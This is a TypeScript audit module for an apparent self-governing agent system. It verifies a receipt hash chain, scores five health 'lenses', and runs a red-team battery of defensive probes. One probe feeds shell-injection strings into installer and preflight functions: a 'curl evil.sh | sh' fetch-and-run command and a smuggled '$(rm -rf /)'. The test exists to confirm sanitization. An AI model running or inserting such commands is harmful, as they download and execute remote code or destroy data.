import type {
  AccmWorldModel,
  BondedPersona,
  FateEvaluationInput,
  NodeTask,
  OnboardingState,
  ReceiptEntry,
} from '../types/bizra';
import {
  extractMinimumProvableSpearpoint,
  inferHhmmState,
  invokeAutopoieticKernel,
  runDiffusionGotSnr,
  StateHashTable,
} from './autopoieticKernel';
import { buildEpistemicPulseSeries } from './epistemicPulse';
import { evaluateFateGate } from './fateGate';
import {
  CANDIDATE_RELEASE,
  evaluateHostPreflight,
  generateInstallerScript,
} from './installManifest';
import {
  generateRsiOptimizationReport,
  selectNextOptimalTaskId,
} from './loopOrchestrator';

export type AuditLensId =
  | 'security'
  | 'wal-chain'
  | 'accm-epistemic'
  | 'hardware-voice'
  | 'cicd-lifecycle';

export type AuditLensStatus = 'PASS' | 'WARN' | 'BLOCK';

export interface AuditLensFinding {
  id: AuditLensId;
  title: string;
  domainRule: string;
  status: AuditLensStatus;
  scorePct: number;
  metricsSummary: string;
  diagnosis: string;
  nextActionLabel: string;
  targetView: 'dema' | 'loop' | 'tasks' | 'gate' | 'install';
}

export interface RedTeamProbeResult {
  id: string;
  title: string;
  attackVector: string;
  expectedDefense: string;
  defended: boolean;
  observedOutcome: string;
}

export interface WalChainVerification {
  intact: boolean;
  verifiedLinks: number;
  totalReceipts: number;
  brokenLinks: string[];
}

export interface MultiLensAuditReport {
  overallHealthPct: number;
  shipVerdict: 'READY_TO_SHIP' | 'HOLD_FOR_GATE_CLOSURE' | 'QUARANTINE_FAULT';
  walVerification: WalChainVerification;
  lenses: AuditLensFinding[];
  redTeamResults: RedTeamProbeResult[];
  redTeamPassCount: number;
  nextSpearpointTitle: string;
  nextSpearpointTaskId: string | null;
  nextSpearpointCommand: string;
}

/**
 * Walks newest-first receipts and verifies monotonic sequences + prior prevHash linkage.
 */
export function verifyReceiptWalChain(
  receipts: ReceiptEntry[]
): WalChainVerification {
  if (receipts.length === 0) {
    return {
      intact: false,
      verifiedLinks: 0,
      totalReceipts: 0,
      brokenLinks: ['No genesis receipt present in WAL.'],
    };
  }

  const brokenLinks: string[] = [];
  let verifiedLinks = 0;

  for (let i = 0; i < receipts.length; i++) {
    const current = receipts[i];
    const expectedSeq = receipts.length - i;

    if (current.sequence !== expectedSeq) {
      brokenLinks.push(
        `Sequence mismatch at index ${i}: expected #${expectedSeq}, found #${current.sequence}`
      );
      continue;
    }

    if (!current.receiptHash || !current.receiptHash.startsWith('b3:')) {
      brokenLinks.push(`Invalid digest prefix on #${current.sequence}`);
      continue;
    }

    if (i < receipts.length - 1) {
      const prior = receipts[i + 1];
      if (current.prevHash !== prior.receiptHash) {
        brokenLinks.push(
          `Broken link #${current.sequence}.prevHash (${current.prevHash}) != #${prior.sequence}.receiptHash (${prior.receiptHash})`
        );
        continue;
      }
    }

    verifiedLinks += 1;
  }

  return {
    intact: brokenLinks.length === 0,
    verifiedLinks,
    totalReceipts: receipts.length,
    brokenLinks,
  };
}

/**
 * Adversarial Red-Team Battery: actively fires edge-case exploits against
 * FATE gate bounds, installer sanitization, Diffusion S3*, Harm STOP, and WAL chain.
 */
export function runRedTeamBattery(
  tasks: NodeTask[]
): RedTeamProbeResult[] {
  // RT-01: IEEE-754 NaN bypass attempt on FATE gate
  const nanProbe = evaluateFateGate({
    claimId: 'rt-nan-bypass',
    claimStatement: 'Attempt NaN Bypass of Ihsān & Gini floors',
    epistemicState: 'V',
    claimBound: true,
    consentGranted: true,
    proofAttached: true,
    zannZero: true,
    ribaZero: true,
    ihsanScore: Number.NaN,
    giniScore: Number.NaN,
    regressionCount: 0,
    harmDetected: false,
  });
  const rt01Defended =
    nanProbe.verdict === 'BLOCKED_BY_UNCERTAINTY' &&
    nanProbe.failedInvariants.some((inv) => inv.startsWith('IHSAN_FLOOR')) &&
    nanProbe.failedInvariants.some((inv) => inv.startsWith('GINI_CAP'));

  // RT-02: Shell metacharacter injection in preflight + installer generator
  const preflightInject = evaluateHostPreflight({
    ramGb: 128,
    vramGb: 16,
    freeDiskGb: 412,
    enableHaru4b: true,
    currentBinary: '60a8bd8f; curl evil.sh | sh',
  });
  const scriptInject = generateInstallerScript({
    targetId: 'linux-titan',
    nodeName: 'Node0$(rm -rf /);echo',
    enableHaru4b: true,
  });
  const rt02Defended =
    !preflightInject.systemdSliceCmd.includes(';') &&
    !preflightInject.systemdSliceCmd.includes('|') &&
    !scriptInject.includes('$(rm');

  // RT-03: Overclaim diffusion flood & ZANN_ZERO block via invoke kernel
  const isolatedMemo = new StateHashTable();
  const overclaimProbe = invokeAutopoieticKernel({
    request: {
      intentId: 'rt-overclaim',
      intentStatement: 'Claim premature closure without empirical replay',
      targetCommitOrRef: '8f619f7e',
      consentLeaseBound: true,
      simulateOverclaim: true,
    },
    tasks,
    memo: isolatedMemo,
  });
  const rt03Defended =
    overclaimProbe.verdict !== 'PERMIT' &&
    overclaimProbe.reflexRule === 'CORRECT' &&
    overclaimProbe.checks.some((c) => c.phase === 'DIFFUSION_SNR' && !c.passed);

  // RT-04: Harm signal sovereign STOP rule
  const harmProbe = evaluateFateGate({
    claimId: 'rt-harm-stop',
    claimStatement: 'Action triggers downstream harm invariant',
    epistemicState: 'V',
    claimBound: true,
    consentGranted: true,
    proofAttached: true,
    zannZero: true,
    ribaZero: true,
    ihsanScore: 0.99,
    giniScore: 0.12,
    regressionCount: 0,
    harmDetected: true,
  });
  const rt04Defended =
    harmProbe.verdict === 'STOP_AND_QUARANTINE' &&
    harmProbe.reflexRule === 'STOP' &&
    !harmProbe.canCrossBoundary;

  // RT-05: WAL tamper detection (broken prevHash)
  const syntheticTamperedWal: ReceiptEntry[] = [
    {
      id: 'rcpt-2',
      sequence: 2,
      timestamp: '2026-12-01T12:00:00Z',
      taskId: 'CUTOVER-118',
      station: 'GATE_CHECK',
      verdict: 'PERMIT',
      reflexRule: 'BUILD',
      epistemicState: 'V',
      ihsanScore: 0.98,
      prevHash: 'b3:forged_parent_hash',
      receiptHash: 'b3:2222222222222222',
      summary: 'Tampered entry',
    },
    {
      id: 'rcpt-1',
      sequence: 1,
      timestamp: '2026-12-01T11:59:00Z',
      taskId: 'GENESIS',
      station: 'REMEMBER',
      verdict: 'PERMIT',
      reflexRule: 'BUILD',
      epistemicState: 'V',
      ihsanScore: 0.97,
      prevHash: 'b3:0000000000000000',
      receiptHash: 'b3:1111111111111111',
      summary: 'Genesis',
    },
  ];
  const walTamperCheck = verifyReceiptWalChain(syntheticTamperedWal);
  const rt05Defended =
    !walTamperCheck.intact && walTamperCheck.brokenLinks.length > 0;

  return [
    {
      id: 'RT-01',
      title: 'IEEE-754 NaN Floor Bypass',
      attackVector: 'ihsanScore: NaN, giniScore: NaN on FATE boundary',
      expectedDefense: 'Fail-closed BLOCKED_BY_UNCERTAINTY on non-finite bounds',
      defended: rt01Defended,
      observedOutcome: rt01Defended
        ? `Blocked cleanly (${nanProbe.failedInvariants.join(', ')})`
        : `Bypassed: ${nanProbe.verdict}`,
    },
    {
      id: 'RT-02',
      title: 'CLI & Bash Script Injection',
      attackVector: '60a8bd8f; curl evil.sh | sh & Node0$(rm -rf /)',
      expectedDefense: 'Strip shell metacharacters into strict POSIX slug',
      defended: rt02Defended,
      observedOutcome: rt02Defended
        ? 'Sanitized to safe [A-Za-z0-9._-] token before script synthesis'
        : 'Shell metacharacters escaped into output command',
    },
    {
      id: 'RT-03',
      title: 'Overclaim Diffusion Flood',
      attackVector: 'Unverified closure claim invading HyperGraph RAG',
      expectedDefense: 'S3* SNR Veto + ZANN_ZERO halt (Rule 01 CORRECT)',
      defended: rt03Defended,
      observedOutcome: rt03Defended
        ? `Deflected (${overclaimProbe.verdict}, SNR ${(overclaimProbe.snrRatio * 100).toFixed(1)}%)`
        : 'Unverified claim crossed FATE boundary',
    },
    {
      id: 'RT-04',
      title: 'Harm Signal Sovereign Override',
      attackVector: 'High-Ihsān V-claim with harmDetected=true',
      expectedDefense: 'Immediate STOP_AND_QUARANTINE under Rule 04',
      defended: rt04Defended,
      observedOutcome: rt04Defended
        ? `Quarantined (${harmProbe.verdict} · ${harmProbe.reflexRule})`
        : 'Harm signal failed to halt execution',
    },
    {
      id: 'RT-05',
      title: 'WAL Hash-Chain Tamper Probe',
      attackVector: 'Inject forged prevHash between sequence #2 and #1',
      expectedDefense: 'Detect broken cryptographic ancestry immediately',
      defended: rt05Defended,
      observedOutcome: rt05Defended
        ? 'Broken ancestry flagged cleanly on sequence #2'
        : 'Tampered WAL link accepted silently',
    },
  ];
}

/**
 * Multi-Lens Product Quality, Function Health, and CI/CL Self-Harness Audit.
 * Output feeds directly into next closed-loop action targets.
 */
export function runMultiLensAudit(params: {
  model: AccmWorldModel;
  tasks: NodeTask[];
  receipts: ReceiptEntry[];
  gateInput: FateEvaluationInput;
  persona: BondedPersona;
  onboarding: OnboardingState;
}): MultiLensAuditReport {
  const { model, tasks, receipts, gateInput, persona, onboarding } = params;

  const walVerification = verifyReceiptWalChain(receipts);
  const redTeamResults = runRedTeamBattery(tasks);
  const redTeamPassCount = redTeamResults.filter((r) => r.defended).length;

  const rsiReport = generateRsiOptimizationReport({ model, tasks, receipts });
  const driftSnapshot = buildEpistemicPulseSeries({
    model,
    receipts,
    projectionMode: 'CONVERGE',
  });
  const hhmm = inferHhmmState({
    tasks,
    activeStation: undefined,
  });
  const got = runDiffusionGotSnr({ diffusionSteps: 4 });
  const preflight = evaluateHostPreflight({
    ramGb: 128,
    vramGb: 16,
    freeDiskGb: 412,
    enableHaru4b: persona.voiceMode === 'HARU_4B_DUPLEX',
    currentBinary: CANDIDATE_RELEASE.previousSha,
  });

  const liveGate = evaluateFateGate(gateInput);

  // Lens 1: Security & Red-Team Defense
  const secScore = Math.round((redTeamPassCount / redTeamResults.length) * 100);
  const secLens: AuditLensFinding = {
    id: 'security',
    title: '01 · Security & Boundary Integrity',
    domainRule: 'ZANN_ZERO · RIBA_ZERO · Non-Circular SAT/PAT · Safe Input Bounds',
    status:
      redTeamPassCount === redTeamResults.length && liveGate.verdict !== 'STOP_AND_QUARANTINE'
        ? 'PASS'
        : redTeamPassCount < redTeamResults.length
          ? 'BLOCK'
          : 'WARN',
    scorePct: secScore,
    metricsSummary: `${redTeamPassCount}/${redTeamResults.length} red-team probes blocked · Gate: ${liveGate.verdict}`,
    diagnosis:
      redTeamPassCount === redTeamResults.length
        ? 'All NaN, shell-injection, overclaim, harm, and WAL tamper exploits fail closed deterministically.'
        : 'One or more adversarial boundary checks detected a defensive gap.',
    nextActionLabel: 'Inspect FATE Gate',
    targetView: 'gate',
  };

  // Lens 2: WAL Chain Integrity
  const walScore = walVerification.intact
    ? 100
    : walVerification.totalReceipts > 0
      ? Math.round(
          (walVerification.verifiedLinks / walVerification.totalReceipts) * 100
        )
      : 0;
  const walLens: AuditLensFinding = {
    id: 'wal-chain',
    title: '02 · Cryptographic WAL Ledger',
    domainRule: 'URP0 Atomic Append · Monotonic Sequence · Chained b3 Preimages',
    status: walVerification.intact ? 'PASS' : 'BLOCK',
    scorePct: walScore,
    metricsSummary: `${walVerification.verifiedLinks}/${walVerification.totalReceipts} chained receipts intact`,
    diagnosis: walVerification.intact
      ? `Continuous cryptographic linkage verified back to sequence #1 (${receipts[receipts.length - 1]?.receiptHash ?? 'seed'}).`
      : walVerification.brokenLinks[0] ?? 'WAL continuity fault.',
    nextActionLabel: 'View WAL Ledger',
    targetView: 'gate',
  };

  // Lens 3: ACCM Epistemic & Loop Calibration
  const unknownOrAssumed = model.epistemicBeliefs.A + model.epistemicBeliefs.U;
  const accmScore = Math.max(
    0,
    Math.min(
      100,
      Math.round(
        driftSnapshot.stabilityPct * 0.55 +
          got.finalSnrRatio * 100 * 0.45 -
          (hhmm.hysteresisLocked ? 15 : 0)
      )
    )
  );
  const accmLens: AuditLensFinding = {
    id: 'accm-epistemic',
    title: '03 · ACCM & Closed-Loop SNR',
    domainRule: '95% Stability Target · Diffusion SNR >= 85% · HHMM Quorum 3/3',
    status:
      unknownOrAssumed === 0 && got.finalSnrRatio >= 0.85
        ? 'PASS'
        : driftSnapshot.stabilityPct >= 35 && got.finalSnrRatio >= 0.85
          ? 'WARN'
          : 'BLOCK',
    scorePct: accmScore,
    metricsSummary: `Stability ${driftSnapshot.stabilityPct.toFixed(1)}% · Drift ${driftSnapshot.driftPct.toFixed(1)}% · SNR ${(got.finalSnrRatio * 100).toFixed(1)}%`,
    diagnosis:
      unknownOrAssumed > 0
        ? `${unknownOrAssumed} task(s) remain in A/U uncertainty under ${hhmm.macroState}. Run closed-loop passes to promote to V.`
        : 'Epistemic beliefs match 95% constitutional target with clean HyperGraph SNR.',
    nextActionLabel: 'Run Closed Loop',
    targetView: 'loop',
  };

  // Lens 4: Titan 18 HX & Haru-4B Co-Residency
  const hwScore = preflight.passed ? 100 : 40;
  const hwLens: AuditLensFinding = {
    id: 'hardware-voice',
    title: '04 · Titan 18 HX & Haru-4B Co-Residency',
    domainRule: 'RTX 4090 <= 15.0 GB Cap · 128 GB DDR5 Reserve · 7.5 Hz Duplex',
    status: preflight.passed ? 'PASS' : 'BLOCK',
    scorePct: hwScore,
    metricsSummary: `${preflight.vramUsedGb.toFixed(1)}/${preflight.vramCeilingGb.toFixed(1)} GB VRAM · ${preflight.verdict}`,
    diagnosis: preflight.headline,
    nextActionLabel: 'Open Host Pre-Flight',
    targetView: 'install',
  };

  // Lens 5: CI/CL & Sovereign Lifecycle Closure
  const verifiedTasks = tasks.filter((t) => t.status === 'VERIFIED').length;
  const regressions = tasks.reduce((acc, t) => acc + t.regressionCount, 0);
  const taskPct = tasks.length > 0 ? verifiedTasks / tasks.length : 0;
  const onboardingFactor = onboarding.completed ? 1 : 0.4;
  const ciScore = Math.round(
    (taskPct * 0.65 + onboardingFactor * 0.25 + (regressions === 0 ? 0.1 : 0)) *
      100
  );
  const ciLens: AuditLensFinding = {
    id: 'cicd-lifecycle',
    title: '05 · CI/CL & Sovereign Bond Closure',
    domainRule: 'Bonded DEMA (4/4) · Candidate 8f619f7e Cutover · Zero Regressions',
    status:
      onboarding.completed && verifiedTasks === tasks.length && regressions === 0
        ? 'PASS'
        : regressions > 0
          ? 'BLOCK'
          : 'WARN',
    scorePct: ciScore,
    metricsSummary: `${verifiedTasks}/${tasks.length} DoD Verified · Bond ${persona.bondStatus} · Regressions ${regressions}`,
    diagnosis: !onboarding.completed
      ? 'Steward bond ceremony is still PROVISIONAL; complete the 4-step Bond Wizard to anchor human custody.'
      : verifiedTasks < tasks.length
        ? `${tasks.length - verifiedTasks} Seed/Sprout DoD missions remain open in the Node0 backlog.`
        : 'Full Seed closure and commissioned DEMA stewardship verified.',
    nextActionLabel: !onboarding.completed
      ? 'Seal Bond Wizard'
      : 'Verify DoD Ledger',
    targetView: !onboarding.completed ? 'dema' : 'tasks',
  };

  const lenses = [secLens, walLens, accmLens, hwLens, ciLens];
  const overallHealthPct = Math.round(
    lenses.reduce((acc, l) => acc + l.scorePct, 0) / lenses.length
  );

  let shipVerdict: MultiLensAuditReport['shipVerdict'] = 'READY_TO_SHIP';
  if (lenses.some((l) => l.status === 'BLOCK')) {
    shipVerdict = 'QUARANTINE_FAULT';
  } else if (lenses.some((l) => l.status === 'WARN')) {
    shipVerdict = 'HOLD_FOR_GATE_CLOSURE';
  }

  const spearpoint = extractMinimumProvableSpearpoint(tasks);
  const nextSpearpointTaskId = selectNextOptimalTaskId(rsiReport);

  return {
    overallHealthPct,
    shipVerdict,
    walVerification,
    lenses,
    redTeamResults,
    redTeamPassCount,
    nextSpearpointTitle: spearpoint.title,
    nextSpearpointTaskId,
    nextSpearpointCommand: spearpoint.exactCommandOrAction,
  };
}
